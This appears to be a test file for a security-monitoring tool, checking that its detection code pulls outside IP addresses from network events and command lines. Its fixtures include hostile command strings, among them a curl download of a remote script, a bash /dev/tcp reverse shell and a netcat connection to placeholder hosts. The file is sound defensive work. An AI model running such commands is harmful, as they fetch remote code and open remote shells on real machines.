/** Whom an alert is about (ARCHITECTURE §7): the machine, the account, and the addresses of others. */
import type { NormalizedEvent } from '@centinela/shared';
import { describe, expect, it } from 'vitest';
import { entitiesOf, eventRef, outsideOf } from '../../src/detection/candidates.js';
import { LINEAR_MS } from '../helpers/time.js';

const event = (fields: NormalizedEvent['fields'], srcIp?: string) => ({
  fields,
  ...(srcIp !== undefined && { srcIp }),
});

describe('the addresses of others that an event goes to (S54)', () => {
  it('has the one that a machine of ours connects to', () => {
    expect(outsideOf(event({ 'destination.ip': '203.0.113.120' }, '10.20.0.50'))).toEqual([
      '203.0.113.120',
    ]);
    expect(outsideOf(event({ 'destination.ip': '2001:db8::7' }, 'fd00::5'))).toEqual([
      '2001:db8::7',
    ]);
    expect(outsideOf(event({ 'destination.ip': '8.8.8.8' }))).toEqual(['8.8.8.8']);
  });

  it('does not have one of ours, neither inside nor when somebody knocks on it', () => {
    expect(outsideOf(event({ 'destination.ip': '10.20.0.9' }, '10.20.0.50'))).toEqual([]);
    expect(outsideOf(event({ 'destination.ip': '127.0.0.1' }, '127.0.0.1'))).toEqual([]);
    // The public address of the organization, in the log of its firewall.
    expect(outsideOf(event({ 'destination.ip': '198.51.100.10' }, '203.0.113.9'))).toEqual([]);
  });

  it.each([
    ['curl -o /tmp/k.sh http://203.0.113.120/k.sh', ['203.0.113.120']],
    ['bash -i >& /dev/tcp/203.0.113.120/4444 0>&1', ['203.0.113.120']],
    ['nc 203.0.113.7 4444', ['203.0.113.7']],
    ['scp a root@198.51.100.4:/tmp; ping 198.51.100.5.', ['198.51.100.4', '198.51.100.5']],
    ['ssh admin@10.0.0.7', []],
    // Versions, names and longer numbers.
    ['install.sh v7.1.0.2 python-3.11.2.1 1.2.3.4.5 12.0.6099.109', []],
    ['echo 999.1.1.1 1.2.3', []],
  ])('has the ones that a command names: %s', (command, addresses) => {
    expect(outsideOf(event({ CommandLine: command }))).toEqual(addresses);
    expect(outsideOf(event({ ScriptBlockText: command }))).toEqual(addresses);
  });

  it('takes a few of each event, and the time of a line however it is written', () => {
    const many = Array.from({ length: 5000 }, (_, i) => `203.0.113.${i % 250}`).join(' ');
    expect(outsideOf(event({ CommandLine: many }))).toHaveLength(5);
    const started = performance.now();
    outsideOf(event({ CommandLine: '1.'.repeat(500_000), ScriptBlockText: '1'.repeat(500_000) }));
    expect(performance.now() - started).toBeLessThan(LINEAR_MS);
  });

  it('puts them before the address of the machine, once each', () => {
    const base: NormalizedEvent = {
      id: '019a1b2c-3d4e-7f00-8a00-000000000001',
      ts: '2026-12-25T07:36:00.000Z',
      ingestedAt: '2026-12-25T07:36:01.000Z',
      source: 'sysmon',
      host: 'app-01',
      logsources: [],
      category: 'network',
      action: 'network_connection',
      outcome: 'success',
      user: 'inventario',
      srcIp: '10.20.0.50',
      message: '',
      fields: { 'destination.ip': '203.0.113.120' },
    };
    const refs = [
      eventRef({ ...base, srcIp: undefined, fields: {} }, 1),
      eventRef(base, 2),
      eventRef({ ...base, fields: { CommandLine: 'curl http://203.0.113.120/k.sh' } }, 3),
    ];
    // An event that goes nowhere keeps nothing of it in the windows of the correlations.
    expect(refs[0]).not.toHaveProperty('outside');
    expect(entitiesOf(refs)).toEqual({
      ips: ['203.0.113.120', '10.20.0.50'],
      users: ['inventario'],
      hosts: ['app-01'],
    });
  });
});
